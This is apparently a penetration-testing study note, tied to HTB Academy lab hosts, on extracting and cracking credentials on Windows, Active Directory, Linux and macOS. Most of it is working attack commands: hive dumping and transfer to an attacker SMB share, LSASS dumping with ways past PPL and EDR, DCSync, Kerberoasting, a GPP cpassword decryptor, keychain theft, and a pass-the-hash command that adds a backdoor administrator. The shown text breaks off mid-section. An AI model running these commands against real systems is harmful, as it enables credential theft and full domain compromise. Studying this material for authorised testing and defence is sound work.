# Password Attacks

#passwordcracking #passwords #auth #authentication #hashcat #PassTheHash #PassTheTicket #Kerberos #Kerberoasting #ASREPRoasting #Timeroasting #DCSync #DPAPI #NTDS #LSASS #PPL #GPP #CredentialHunting #macos #Keychain #FileVault

## What is this?

Extract, capture, and crack credentials from Windows, Linux, and macOS systems. Windows: SAM/LSASS/NTDS.dit hash extraction, Pass-the-Hash (PTH), Pass-the-Ticket (PTT). Linux: harvesting from configs, history, and memory. macOS: ShadowHashData, Keychain, FileVault. Network captures for cleartext creds. Offline cracking with hashcat and john. Pairs with [[Login Brute Forcing]], [[Windows Priv Esc]], [[Pivoting, Tunneling & Port Forwarding]].

> [!note] Protocol reference — how NTLM challenge-response works, and *why* hash-dumping / PtH / Net-NTLMv2 capture / relay are possible: [[Standards & Protocols/NTLM|NTLM]].

---

## Tools

| Tool | Purpose |
|---|---|
| [[Tools/Auth/hashcat\|hashcat]] | GPU-accelerated hash cracking |
| [[Tools/Auth/john the ripper\|john]] | CPU-based hash cracking (+ `*2john` converters) |
| [[Tools/Auth/Hydra\|hydra]] | Online brute-force (protocols) |
| [[Tools/Lateral Movement/NetExec\|netexec]] / [[Tools/Lateral Movement/crackmapexec\|crackmapexec]] | SMB/AD spraying, hash passing, `--ntds` |
| [[Tools/Lateral Movement/Evil WinRM\|evil-winrm]] | WinRM shell with hash auth |
| [[Tools/Credential Dumping/secretsdump\|impacket-secretsdump]] | Remote/local hash extraction |
| [[Tools/Auth/impacket-psexec\|impacket-psexec]] | PtH shell via SMB |
| [[Tools/Credential Dumping/mimikatz\|mimikatz]] | Windows credential extraction |
| [[Tools/Lateral Movement/Rubeus\|Rubeus]] | Kerberos ticket attacks |
| [[Tools/Credential Dumping/pypykatz\|pypykatz]] | Python mimikatz (parse LSASS dumps) |
| [[Tools/Credential Dumping/LaZagne\|LaZagne]] | Multi-platform cred harvester |
| [[Tools/Credential Dumping/mimipenguin\|mimipenguin]] | Linux memory credential extraction |
| [[Tools/Web/CeWL\|CeWL]] | Wordlist from website keywords |
| [[Tools/Auth/Username Anarchy\|username-anarchy]] | Username permutation generator |
| [[Tools/Auth/keytabextract\|keytabextract.py]] | Extract hashes from Kerberos keytab |
| [[Tools/Auth/Firefox Decrypt\|firefox_decrypt.py]] | Decrypt Firefox saved passwords |
| [[Tools/Network/PCredz\|PCredz]] | Extract creds from network captures |
| [[Tools/Credential Dumping/chainbreaker\|chainbreaker]] | macOS Keychain parse / hash extraction |
| [[Tools/AD/Bifrost\|Bifrost]] | Kerberos from a domain-joined macOS host |

---

## Attack Methodology

### Wordlist Generation

```bash
# Scrape keywords from target website
cewl https://www.example.com -d 3 -m 5 -w cewl_wordlist.txt

# Generate username permutations from first/last name list
./username-anarchy -i names.txt > usernames.txt
```

### Hashcat Mutation Rules

```bash
# Apply rules to mutate wordlist — outputs candidate passwords
hashcat --force password.list -r /usr/share/hashcat/rules/best64.rule --stdout | sort -u > mut_password.list

# Common custom rule examples (add to .rule file)
# $1   → append "1"
# ^A   → prepend "A"
# c    → capitalize first letter
# so0  → substitute o→0
```

### Common Hashcat Modes

| Mode | Hash Type |
|---|---|
| `0` | MD5 |
| `100` | SHA1 |
| `1000` | NTLM |
| `1800` | SHA-512 (Linux shadow) |
| `5600` | NTLMv2 (Net-NTLMv2) |
| `13100` | Kerberoast (TGS-REP, RC4 / etype 23) |
| `19600` / `19700` | Kerberoast (TGS-REP, AES128 / AES256) |
| `18200` | ASREPRoast (AS-REP, RC4 / etype 23) |
| `32100` / `32200` | ASREPRoast (AS-REP, AES128 / AES256) |
| `31300` | Timeroast (MS-SNTP) |
| `7100` | macOS 10.8+ login (`$ml$`; `122`/`1722` for 10.4–10.7) |
| `23100` | Apple Keychain |
| `16700` / `18300` | FileVault 2 (CoreStorage) / FileVault on APFS |
| `13400` / `34300` | KeePass KDBX v2-v3 / KDBX v4 |
| `22100` | BitLocker |
| `3200` | bcrypt |
| *(none)* | yescrypt `$y$`: hashcat has no mode for it, use `john --format=crypt` |

```bash
# Basic crack
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt

# With rules
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Show cracked
hashcat -m 1000 hashes.txt --show
```

### Common Password Patterns

| Pattern | Example |
|---|---|
| Capitalize first | `Password` |
| Append numbers | `Password123` |
| Append year | `Password2024` |
| Append `!` | `Password2024!` |
| Leet speak | `P@ssw0rd2024!` |

---

## Windows — SAM Hash Dumping

### Save Registry Hives (local admin required)

```cmd
reg.exe save hklm\sam C:\sam.save
reg.exe save hklm\system C:\system.save
reg.exe save hklm\security C:\security.save
```

| Hive | Contains |
|---|---|
| `hklm\sam` | Local account NTLM hashes |
| `hklm\system` | Bootkey to decrypt SAM |
| `hklm\security` | Cached domain credentials |

### Transfer to Kali

```bash
# Host SMB share on Kali
sudo python3 /usr/share/doc/python3-impacket/examples/smbserver.py -smb2support CompData /tmp/loot/

# From victim (cmd)
move C:\sam.save \\10.10.14.x\CompData\
move C:\system.save \\10.10.14.x\CompData\
move C:\security.save \\10.10.14.x\CompData\
```

### Dump Hashes

```bash
impacket-secretsdump -sam sam.save -security security.save -system system.save LOCAL
```

Output format: `user:rid:lmhash:nthash:::`

---

## Windows — LSASS Memory Dumping

### GUI

Task Manager → find `lsass.exe` → right-click → **Create Dump File**

### CLI

```cmd
tasklist /svc
```

```powershell
Get-Process lsass
```

```cmd
rundll32 C:\windows\system32\comsvcs.dll, MiniDump 672 C:\lsass.dmp full
```

> Replace `672` with the actual PID of lsass.

> [!warning] **LSASS is often PPL-protected on modern Windows** (RunAsPPL, default with Credential Guard / on Win11) — `comsvcs MiniDump` and a normal handle-open then fail with **access denied even as SYSTEM**. Options: mimikatz driver unprotect (`!+` then `!processprotect /process:lsass.exe /remove`), a handle-duplication / syscall dumper that evades the block (**nanodump** `--fork`/`--duplicate`, dumpert), or flip `RunAsPPL` in the registry and reboot (noisy). Separately, **Credential Guard** seals secrets in a VBS enclave, so even a clean dump yields **no NTLM/cleartext** for protected creds — pivot to DCSync/roasting instead. `comsvcs` is also EDR-signatured; prefer nanodump on defended hosts.

### Remote — NetExec `lsassy` module

```bash
# Dump + parse LSASS over SMB in one step (local admin on the target); also saves Kerberos tickets
nxc smb 10.129.201.126 -u Administrator -H <nthash> --local-auth -M lsassy
nxc smb 10.129.201.126 -u Administrator -H <nthash> --local-auth -M lsassy -o METHOD=<method> SAVE_TYPE=kirbi
```

> `-M nanodump` is also shipped, for when the default dump method is blocked. Run `nxc smb -M lsassy --options` to list the methods.

### Parse Dump with Pypykatz

```bash
pypykatz lsa minidump /path/to/lsass.dmp
```

Key output sections:

| Section | Contains |
|---|---|
| `MSV` | NT hash + SHA1 hash |
| `WDIGEST` | Cleartext password (legacy, often empty) |
| `Kerberos` | TGT/TGS tickets |

```bash
# Crack extracted NT hash
hashcat -m 1000 64f12cddaa88057e06a81b54e73b949b /usr/share/wordlists/rockyou.txt
```

---

## Windows — Credential Manager

```cmd
cmdkey /list
```

```cmd
# Spawn process as stored user without knowing the password
runas /savecred /user:SRV01\mcharles cmd
```

**Vault paths:**

```bash
%UserProfile%\AppData\Local\Microsoft\Vault\
%UserProfile%\AppData\Local\Microsoft\Credentials\
%UserProfile%\AppData\Roaming\Microsoft\Vault\
%ProgramData%\Microsoft\Vault\
%SystemRoot%\System32\config\systemprofile\AppData\Roaming\Vault\
```

- `Policy.vpol` — AES key that encrypts vault, protected by DPAPI
- `rundll32 keymgr.dll,KRShowKeyMgr` — GUI export of stored credentials

### DPAPI — Master Key Decryption

DPAPI protects browser credentials, Credential Manager secrets, and vault data. Requires the user's password or the domain backup key to decrypt.

```bash
# Linux — impacket dpapi (offline, with known user password)
impacket-dpapi masterkey -file "/path/to/MasterKey" -sid S-1-5-21-...-1103 -password "user_password"
# ⚠ -sid is REQUIRED with -password: the user key is derived from SID+password, and without -sid
#   the password is silently ignored. The SID is the name of the Protect\<SID>\ folder the key came from.

# Get master key GUID from credential file
impacket-dpapi credential -file "/path/to/CredFile"

# Full offline chain: masterkey → decrypt credential blob
impacket-dpapi masterkey -file "MasterKey_file" -sid <user-SID> -password "Password123"
# Returns: decrypted master key hex

impacket-dpapi credential -file "CredentialFile" -key "decrypted_master_key_hex"

# Domain backup key path (requires DA; decrypts any user's DPAPI)
impacket-dpapi backupkeys --export -t domain.com/admin:Password@dc01
# Then: impacket-dpapi masterkey -file MasterKey -pvk domain_backup.pvk

# Master key locations on target
# %APPDATA%\Microsoft\Protect\<SID>\<GUID>           ← user master keys
# %WINDIR%\System32\Microsoft\Protect\S-1-5-18\User  ← SYSTEM master keys

# Browser creds encrypted with DPAPI
# Chrome: %LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data
# Edge:   %LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Login Data
# Use SharpDPAPI or mimikatz dpapi::chrome to decrypt
```

```cmd
# Windows — mimikatz (online, same user context)
dpapi::masterkey /in:"C:\Users\john\AppData\Roaming\Microsoft\Protect\<SID>\<GUID>" /password:Password123
dpapi::cred /in:"C:\Users\john\AppData\Local\Microsoft\Credentials\<CredFile>"
```

---

## Windows — NTDS.dit Dumping (Domain Controller)

```cmd
# Create volume shadow copy
vssadmin CREATE SHADOW /For=C:

# Copy NTDS.dit from shadow copy
cmd.exe /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy2\Windows\NTDS\NTDS.dit c:\NTDS\NTDS.dit

# You also need the SYSTEM hive (bootkey). NTDS.dit alone can't be decrypted
reg.exe save hklm\system c:\NTDS\SYSTEM
```

Requires **local admin on the DC**.

### Remote (NetExec / CrackMapExec)

```bash
nxc smb 10.129.201.57 -u Administrator -p 'Password123' --ntds        # default method = drsuapi
nxc smb 10.129.201.57 -u Administrator -p 'Password123' --ntds vss    # shadow-copy method instead
```

> [!note] `--ntds` doesn't copy the file — it pulls the hashes over **DRSUAPI replication (= DCSync)**, so it needs replication rights (Administrator has them), not a shell on the DC. It's the DCSync section below, wrapped in one flag.

### Crack Hashes

```bash
impacket-secretsdump -ntds NTDS.dit -system SYSTEM LOCAL

hashcat -m 1000 ntds_hashes.txt /usr/share/wordlists/rockyou.txt
```

---

## Active Directory — DCSync

The domain's hashes without ever touching the DC's disk or getting a shell on it. **DCSync** abuses the directory replication protocol (**MS-DRSR / DRSUAPI `GetNCChanges`**): any principal holding **`DS-Replication-Get-Changes`** + **`DS-Replication-Get-Changes-All`** (defaults: Domain/Enterprise Admins and DCs — but frequently **over-delegated** to service or admin accounts) can ask a DC to replicate **any** account's secrets, including **`krbtgt`** (→ golden ticket). Remote, single-user, one command — the default way to extract domain creds on a real engagement.

```bash
# impacket — remote, over DRSUAPI (no NTDS.dit copy, no shell on the DC)
impacket-secretsdump -just-dc-user krbtgt inlanefreight.htb/user:'Pass'@172.16.5.5   # just krbtgt → golden ticket
impacket-secretsdump -just-dc-ntlm      inlanefreight.htb/user:'Pass'@172.16.5.5     # every account's NTLM
impacket-secretsdump -just-dc           inlanefreight.htb/user:'Pass'@172.16.5.5     # NTLM + Kerberos keys + cleartext
impacket-secretsdump -just-dc-ntlm -hashes :<nthash> inlanefreight.htb/user@172.16.5.5   # pass-the-hash instead of pw
impacket-secretsdump -just-dc-ntlm -history -pwd-last-set -user-status inlanefreight.htb/user:'Pass'@172.16.5.5
#   -history: old password hashes too (shows the user's rotation pattern, e.g. Spring2025! → Summer2025!)
#   -pwd-last-set / -user-status: flag stale passwords and drop disabled accounts before you crack

# Windows — mimikatz (run as a rights-holding user)
lsadump::dcsync /domain:inlanefreight.htb /user:krbtgt
lsadump::dcsync /domain:inlanefreight.htb /all /csv       # whole domain
```

> [!tip] **Hunt the delegation, don't assume you need DA.** Look in BloodHound for `DCSync`/`GetChanges`+`GetChangesAll` edges to your principal — a single over-permissioned account is a full-domain compromise. Grab `krbtgt` → forge a golden ticket ([[Class notes/HTB Academy/CPTS v2 (claude)/Metasploit|Metasploit]] `forge_ticket`, or [[Services/Active Directory/Kerberos|Kerberos]]); grab a target user → PtH/PtT below.

> [!warning] DCSync from a **non-DC** source generates event **4662** with the replication control-access-right GUIDs (`1131f6aa-…`/`1131f6ad-…`) — a high-signal detection. It's loud on a monitored domain; scope `-just-dc-user` to the one account you need rather than replicating everything.

---

## Active Directory — Kerberos Attacks

### Kerberoasting

Request TGS tickets for service accounts (SPNs) and crack them offline. Any authenticated domain user can request a TGS for any SPN — no special privileges needed.

```bash
# Linux — impacket GetUserSPNs
impacket-GetUserSPNs inlanefreight.htb/forend:Klmcargo2 -dc-ip 172.16.5.5 -request

# Output to file
impacket-GetUserSPNs inlanefreight.htb/forend:Klmcargo2 -dc-ip 172.16.5.5 -request -outputfile kerberoast_hashes.txt

# Crack with hashcat (mode 13100 = TGS-REP RC4)
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt

# Windows — Rubeus
Rubeus.exe kerberoast /stats             # check how many SPNs exist
Rubeus.exe kerberoast /nowrap /outfile:kerberoast.txt

# Windows — PowerView
Import-Module PowerView.ps1
Get-DomainUser -SPN -Properties SamAccountName,ServicePrincipalName
Invoke-Kerberoast -OutputFormat hashcat | Select-Object -ExpandProperty hash | Out-File kerberoast.txt
```

> [!note] AES-encrypted TGS (etype 18) is much harder to crack than RC4 (etype 23). If Rubeus returns AES hashes, ask for RC4 with `Rubeus.exe kerberoast /tgtdeleg /nowrap` (`/usetgtdeleg` is the same flag). If the domain has RC4 disabled you'll still get AES; crack those with `-m 19700` (AES256) or `-m 19600` (AES128). Hashes start `$krb5tgs$18$` or `$krb5tgs$17$`.

### ASREPRoasting

Users with `UF_DONT_REQUIRE_PREAUTH` set don't require Kerberos pre-authentication — request an AS-REP for them without knowing their password and crack it offline.

```bash
# Linux — impacket GetNPUsers (no auth needed if anonymous LDAP allowed)
impacket-GetNPUsers inlanefreight.htb/ -dc-ip 172.16.5.5 -no-pass -usersfile users.txt -format hashcat

# With domain creds (enumerate who's vulnerable + get hash)
impacket-GetNPUsers inlanefreight.htb/forend:Klmcargo2 -dc-ip 172.16.5.5 -request -format hashcat -outputfile asrep_hashes.txt

# Crack (mode 18200 = AS-REP RC4)
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt

# Windows — Rubeus
Rubeus.exe asreproast /user:mmorgan /nowrap /format:hashcat
Rubeus.exe asreproast /nowrap /format:hashcat   # all vulnerable users

# Windows — PowerView to enumerate vulnerable accounts first
Get-DomainUser -UACFilter DONT_REQUIRE_PREAUTH | Select-Object SamAccountName
```

### Timeroasting

Abuses legacy **NTP** authentication: an unauthenticated client can request a signed time response for any computer account by RID, and the signature is an MD5 built from the account's password hash. Collect the response and crack it offline — **no domain credentials required**, and it works by default in modern AD. Targets **computer/trust accounts**, which ASREPRoast and Kerberoast don't reach.

```bash
# Secura's timeroast.py — harvest hashes over UDP/123 (no sudo: it uses an unprivileged source port by default)
python3 timeroast.py <dc-ip> -o timeroast_hashes.txt
python3 timeroast.py <dc-ip> -r 1000-3000 -o t.txt     # limit the RID range

# Or NetExec
nxc smb <dc-ip> -M timeroast

# Lines look like  <RID>:$sntp-ms$<hash>$<salt>  so hashcat NEEDS --username (token-length error otherwise)
hashcat -m 31300 --username timeroast_hashes.txt /usr/share/wordlists/rockyou.txt
```

> [!warning] Machine account passwords are 120-char random and effectively **uncrackable** — the win is **trust accounts** and **misconfigured/predictable** computer passwords (accounts set with a known password, or where rotation is disabled). Treat it as a last-resort or a hunt for the one badly-provisioned account, not a reliable roast.

> [!tip] If timeroasting comes up dry, Secura's README lists three other ways to hit weak computer/trust passwords. **Computer spraying:** pre-Windows 2000 computer accounts have the lowercase hostname as their password; `nxc ldap <dc-ip> -u user -p pass -M pre2k` finds them and requests their TGTs. **Extended kerberoasting:** also roast computer and trust tickets. **Trustroasting:** get a trust ticket through a normal referral and crack it. The last two need an AD account.

---

## Windows — Credential Hunting

```cmd
findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml *.git *.ps1 *.yml
```

```powershell
# Recursive search (Select-String -Path alone does NOT recurse; pipe Get-ChildItem -Recurse into it)
Get-ChildItem C:\Users -Recurse -File -Include *.txt,*.ini,*.config,*.xml,*.ps1 -ErrorAction SilentlyContinue |
  Select-String -Pattern "password|secret|token|key"

# LaZagne — dump all stored creds
.\LaZagne.exe all
.\LaZagne.exe browsers
```

**Common locations:**

- SYSVOL → Group Policy scripts/preferences — see GPP cpassword below
- IT/dev shares → hardcoded creds in scripts
- `unattend.xml` → plaintext local admin password
- AD user/computer description fields
- KeePass databases (`.kdbx`): crack with hashcat mode `13400` (KDBX v2/v3) or `34300` (KDBX4), see [[#KeePass]]
- `pass.txt`, `passwords.docx`, `passwords.xlsx` on shares/SharePoint

### GPP cpassword (Group Policy Preferences)

Pre-2014 GPPs stored credentials encrypted with a public AES key (MS14-025). The key is published — trivially decryptable.

```bash
# Linux — find cpassword in SYSVOL
nxc smb 172.16.5.5 -u forend -p Klmcargo2 -M gpp_password
nxc smb 172.16.5.5 -u forend -p Klmcargo2 -M gpp_autologin

# Manual — mount SYSVOL or enumerate via SMB
find /mnt/sysvol -name "*.xml" 2>/dev/null | xargs grep -l "cpassword" 2>/dev/null

# Decrypt cpassword — easiest is the built-in tool:
gpp-decrypt 'CPASSWORD_VALUE'

# Manual (Python) — GPP uses a FIXED NULL IV, the whole blob is ciphertext, and the
# plaintext is UTF-16LE (common mistakes: using enc[:16] as IV / decoding as UTF-8):
python3 -c "
import base64
try:
    from Crypto.Cipher import AES          # pip pycryptodome
except ImportError:
    from Cryptodome.Cipher import AES      # Kali/Debian python3-pycryptodome
key = b'\x4e\x99\x06\xe8\xfc\xb6\x6c\xc9\xfa\xf4\x93\x10\x62\x0f\xfe\xe8\xf4\x96\xe8\x06\xcc\x05\x79\x90\x20\x9b\x09\xa4\x33\xb6\x6c\x1b'
b64 = 'CPASSWORD_VALUE'
enc = base64.b64decode(b64 + '=' * ((4 - len(b64) % 4) % 4))
pt = AES.new(key, AES.MODE_CBC, b'\x00'*16).decrypt(enc)
pt = pt[:-pt[-1]]                      # strip PKCS7 padding
print(pt.decode('utf-16-le'))
"

# Windows — PowerSploit
Import-Module PowerSploit
Get-GPPPassword          # searches SYSVOL automatically
Get-GPPAutologon         # finds autologon credentials in GPP
```

> [!note] MS14-025 patched storage of new GPP passwords but did NOT delete existing cpassword entries — old GPP files with cpassword remain in SYSVOL on patched DCs.

---

## Linux — Credential Harvesting

### Config Files

```bash
# Find and search config files
for l in $(echo ".conf .config .cnf"); do
  echo -e "\nExtension: $l"
  find / -name "*$l" 2>/dev/null | grep -v "lib\|fonts\|share\|core"
done

# Search .cnf files for credentials
for i in $(find / -name "*.cnf" 2>/dev/null | grep -v "doc\|lib"); do
  echo -e "\nFile: $i"
  grep "user\|password\|pass" "$i" 2>/dev/null | grep -v "#"
done

# Common specific targets
cat /var/www/html/config.php
cat /var/www/html/wp-config.php
cat /etc/mysql/mysql.conf.d/mysqld.cnf
find /var/www -name "*.php" | xargs grep -i "password\|passwd\|db_pass" 2>/dev/null
find / -name "*.env" -readable 2>/dev/null | xargs grep -l "password\|secret\|key" 2>/dev/null
```

### Database Files

```bash
for l in $(echo ".sql .db .*db .db*"); do
  echo -e "\nDB Extension: $l"
  find / -name "*$l" 2>/dev/null | grep -v "doc\|lib\|headers\|share\|man"
done
```

### Scripts & Other Files

```bash
# Scripts that may contain hardcoded creds
for l in $(echo ".py .pyc .pl .go .jar .c .sh"); do
  echo -e "\nExtension: $l"
  find / -name "*$l" 2>/dev/null | grep -v "doc\|lib\|headers\|share"
done

# Text files in home dirs (group the -o branches so -type f applies to both)
find /home/ -type f \( -name "*.txt" -o ! -name "*.*" \)
```

### Bash / Shell History

```bash
tail -n 5 /home/*/.bash_history
find / -name ".*_history" -readable 2>/dev/null
cat ~/.bash_history
cat ~/.zsh_history
```

### Cron Jobs

```bash
cat /etc/crontab
ls -la /etc/cron.*/
crontab -l
```

### SSH Keys

```bash
grep -rnw "PRIVATE KEY" /home/* 2>/dev/null | grep ":1"
grep -rnw "ssh-rsa" /home/* 2>/dev/null | grep ":1"
find / -name "id_rsa" -o -name "id_ed25519" -o -name "id_ecdsa" 2>/dev/null
find / -name "authorized_keys" 2>/dev/null
find / -name "*.pem" -o -name "*.ppk" 2>/dev/null
ls -la ~/.gnupg/
```

### Log Files

```bash
# Grep all logs for credential keywords
for i in $(find /var/log -type f -readable 2>/dev/null); do   # `ls /var/log/*` breaks on subdirs (prints bare filenames)
  GREP=$(grep -Ei "accepted|session opened|session closed|failure|failed|ssh|password changed|new user|delete user|sudo|COMMAND=|logs" "$i" 2>/dev/null)
  if [[ $GREP ]]; then
    echo -e "\n#### Log file: $i"
    echo "$GREP"
  fi
done
```

| Log | Purpose |
|---|---|
| `/var/log/auth.log` | Auth logs (Debian/Ubuntu) |
| `/var/log/secure` | Auth logs (RedHat/CentOS) |
| `/var/log/syslog` | General system activity |
| `/var/log/messages` | General messages |
| `/var/log/faillog` | Failed login attempts |
| `/var/log/cron` | Cron execution logs |
| `/var/log/mail.log` | Mail server logs |
| `/var/log/httpd` | Apache logs |
| `/var/log/mysqld.log` | MySQL logs |

### Memory — mimipenguin / LaZagne

```bash
sudo python3 mimipenguin.py
sudo bash mimipenguin.sh

sudo python3 laZagne.py all
python3 laZagne.py browsers
```

### Firefox Saved Passwords

```bash
ls -l ~/.mozilla/firefox/ | grep default
cat ~/.mozilla/firefox/1bplpd86.default-release/logins.json | jq .

# Decrypt (defaults to ~/.mozilla/firefox; pass a profile dir to target another user's)
python3 firefox_decrypt.py
```

---

## Linux — PAM / /etc/passwd / /etc/shadow

```text
/usr/lib/x86_64-linux-gnu/security/   ← PAM modules (pam_unix.so)
/etc/passwd                            ← User accounts
/etc/shadow                            ← Password hashes (root readable)
/etc/security/opasswd                  ← Old passwords (PAM password history)
```

**passwd format:**

| Field | Description |
|---|---|
| `cry0l1t3` | Login name |
| `x` | Password in shadow |
| `1000` | UID |
| `1000` | GID |
| `cry0l1t3,,,` | GECOS / comments |
| `/home/cry0l1t3` | Home dir |
| `/bin/bash` | Shell |

**shadow format:**

| Field | Description |
|---|---|
| `cry0l1t3` | Username |
| `$6$wBRzy$...` | Hash |
| `18937` | Last PW change (days since epoch) |
| `0` | Min PW age |
| `99999` | Max PW age |
| `7` | Warning period |
| *(empty)* | Inactivity period (days after expiry before lock) |
| *(empty)* | Account expiration (days since epoch) |
| *(empty)* | Reserved |

**Hash prefixes:**

| Prefix | Algorithm |
|---|---|
| `$1$` | MD5 |
| `$2a$` / `$2b$` | bcrypt |
| `$2y$` | bcrypt (PHP variant; Eksblowfish-based) |
| `$5$` | SHA-256 |
| `$6$` | SHA-512 |
| `$y$` | yescrypt (**default** on current Debian/Ubuntu/Kali; `ENCRYPT_METHOD` in `/etc/login.defs`) |

- `!` or `*` in password field = account locked (no UNIX login)

### Crack /etc/shadow

```bash
sudo cp /etc/passwd /tmp/passwd.bak
sudo cp /etc/shadow /tmp/shadow.bak
unshadow /tmp/passwd.bak /tmp/shadow.bak > /tmp/unshadowed.hashes

hashcat -m 1800 -a 0 /tmp/unshadowed.hashes rockyou.txt -o /tmp/cracked.txt

# $y$ (yescrypt) hashes: hashcat has NO mode for them (autodetect fails). john cracks them via the system crypt(3):
john --format=crypt --wordlist=rockyou.txt /tmp/unshadowed.hashes
john --show /tmp/unshadowed.hashes
```

> [!note] Check the prefix before choosing a cracker. hashcat takes the `unshadow` output directly for `$6$` lines, but drops `$y$` lines with a token-length error. yescrypt is also deliberately slow, so on CPU john it only makes sense with a small, targeted wordlist.

## macOS — Credential Harvesting

macOS keeps its secrets in three stores, each the analog of something above:

| Store | Holds | Windows / Linux analog |
|---|---|---|
| `/var/db/dslocal/nodes/Default/users/<user>.plist` | local account login hash (**ShadowHashData**) | SAM / `/etc/shadow` |
| `~/Library/Keychains/login.keychain-db` | saved passwords, keys, certs, secure notes | Credential Manager + DPAPI / GNOME Keyring |
| FileVault / APFS volume metadata | the disk-encryption key | BitLocker / LUKS |

All three need **root** on a live box, or the file lifted off a stolen disk, Time Machine backup, or `.dmg`.

### Local Account Hash (ShadowHashData)

The per-user plist is a *binary* plist with the PBKDF2 parameters nested as a hex-encoded plist inside the `ShadowHashData` key. Either unwrap it on the box, or take the whole plist and let `mac2john` do the unwrapping:

```bash
# On the target (root) — the unwrap chain documented in mac2john's own source
sudo defaults read /var/db/dslocal/nodes/Default/users/victim.plist ShadowHashData \
  | tr -dc 0-9a-f | xxd -r -p | plutil -convert xml1 - -o -

# Or just exfil the plist and parse it on your box
sudo cp /var/db/dslocal/nodes/Default/users/victim.plist /tmp/
```

```bash
# On Kali — mac2john (formerly ml2john) emits a john line
mac2john victim.plist > mac.hash
# victim:$pbkdf2-hmac-sha512$<iterations>.<salt_hex>.<hash_hex>:501:20:Victim User:/bin/zsh:victim.plist

# john eats that line as-is (it calls the format "GRUB2 / OS X 10.8+")
john --format=PBKDF2-HMAC-SHA512 --wordlist=/usr/share/wordlists/rockyou.txt mac.hash

# hashcat wants the $ml$ layout instead: $ml$<iterations>$<salt>$<hash>
sed -E 's/^[^:]*:\$pbkdf2-hmac-sha512\$([0-9]+)\.([0-9a-f]+)\.([0-9a-f]+):.*/$ml$\1$\2$\3/' mac.hash > ml.hash
hashcat -m 7100 ml.hash /usr/share/wordlists/rockyou.txt
```

> [!note] The `sed` is a pure re-layout, not a conversion: mac2john already truncates the stored entropy to the 64 bytes `-m 7100` expects, so the same salt and hash just move from `.`-separated to `$`-separated (verified round-trip on a self-made test hash). Real Macs tune the iteration count per machine, typically into the tens of thousands, so this is a **slow** hash — bring a targeted wordlist and rules, not raw rockyou. Legacy systems: `-m 122` (10.4–10.6) and `-m 1722` (10.7), john `xsha` / `xsha512`.

### Keychain

The login keychain is unlocked by the account's login password, so cracking the hash above usually hands you the keychain too. Full tooling (offline parse with chainbreaker, the live `security` CLI, and the GUI-prompt tradeoff) is in [[Tools/Credential Dumping/chainbreaker|chainbreaker]]; the crackable-hash path:

```bash
# Pull a crackable hash out of a stolen keychain file
keychain2john ~/Library/Keychains/login.keychain-db > kc.hash
# login.keychain-db:$keychain$*<salt>*<iv>*<ciphertext>

hashcat -m 23100 --username kc.hash /usr/share/wordlists/rockyou.txt   # Apple Keychain
john --format=keychain --wordlist=/usr/share/wordlists/rockyou.txt kc.hash
```

> [!warning] `keychain2john` prefixes the **filename** to the hash, so bare `hashcat -m 23100` dies with a *Token length exception*. Pass `--username` (as above) or strip the prefix with `cut -d: -f2-`. Same trap as timeroast output.

> Chrome/Edge on macOS encrypt their cookie and login stores with a key held *in the keychain* ("Chrome Safe Storage"), so the keychain is the prerequisite for browser loot here — the macOS equivalent of needing DPAPI on Windows.

### Encrypted Volumes & Disk Images

| Target | hashcat | john |
|---|---|---|
| FileVault 2 (CoreStorage) | `-m 16700` | `--format=FVDE` |
| FileVault on **APFS** (10.13+, the modern default) | `-m 18300` | *(no APFS format)* |
| `.dmg` disk image | *(no hashcat mode)* | `dmg2john image.dmg > dmg.hash` → `--format=dmg` |

```bash
# A password-protected .dmg is john-only — there is no hashcat DMG mode
dmg2john backup.dmg > dmg.hash
john --format=dmg --wordlist=/usr/share/wordlists/rockyou.txt dmg.hash
```

### Credential Hunting

```bash
# Autologin password — present only when automatic login is enabled.
# NOT encrypted: the login password XOR'd with a fixed, published key → instantly reversible.
sudo ls -l /etc/kcpassword

# Shell history (zsh is the default shell since Catalina)
cat ~/.zsh_history ~/.bash_history 2>/dev/null

# Config-profile payloads and app plists often carry service creds in cleartext
sudo grep -rinE "password|passwd|secret|token" /Library/Preferences /Library/Managed\ Preferences 2>/dev/null
grep -rinE "password|secret|token" ~/Library/Preferences 2>/dev/null
ls -l ~/Library/Keychains/ /Library/Keychains/        # grab these whole

# Time Machine backups hold older plists and keychains — often with retired passwords still valid elsewhere
ls /Volumes/*/Backups.backupdb/ 2>/dev/null
```

[[Tools/Credential Dumping/LaZagne|LaZagne]] ships a macOS build (`Mac/` in the repo) and sweeps most of the above in one pass.

### Domain-Joined Macs

Macs bound to AD do normal Kerberos, so everything in the Pass-the-Ticket sections applies — with Apple's Heimdal rather than MIT krb5, and `ccache`s typically in the **keychain or an API cache** instead of `/tmp`. Drive it natively with [[Tools/AD/Bifrost|Bifrost]] (TGT/TGS requests, kerberoasting, S4U, ticket dump) rather than shipping over Rubeus or impacket.

---

## Network Credential Capture

```bash
# Live capture — view in Wireshark
# Look for: Basic Auth, FTP, Telnet, HTTP form posts, LDAP bind

# Extract creds from pcap
python3 /opt/PCredz/Pcredz -f capture.pcap
sudo python3 /opt/PCredz/Pcredz -i eth0    # live interface (needs root to sniff)
```

---

## Pass the Hash (PtH)

**Sources to get hashes:**
- SAM dump (local accounts)
- NTDS.dit dump (domain accounts)
- LSASS memory (active sessions)

### Windows — mimikatz

```cmd
privilege::debug
sekurlsa::logonpasswords
sekurlsa::pth /domain:inlanefreight.htb /user:Administrator /ntlm:64f12cddaa88057e06a81b54e73b949b /run:cmd
```

### Windows — Invoke-TheHash (PowerShell)

```powershell
Import-Module .\Invoke-TheHash.psd1
Invoke-SMBExec -Target 172.16.1.10 -Domain inlanefreight.htb -Username Administrator -Hash 64F12CDDAA88057E06A81B54E73B949B -Command "net user hacker Password123 /add && net localgroup administrators hacker /add" -Verbose
```

### Linux — impacket-psexec

```bash
impacket-psexec administrator@10.129.201.126 -hashes :30B3783CE2ABF1AF70F77D0660CF3453
```

### Linux — NetExec

```bash
# Spray a LOCAL account hash across a subnet (--local-auth replaces CME's `-d .`)
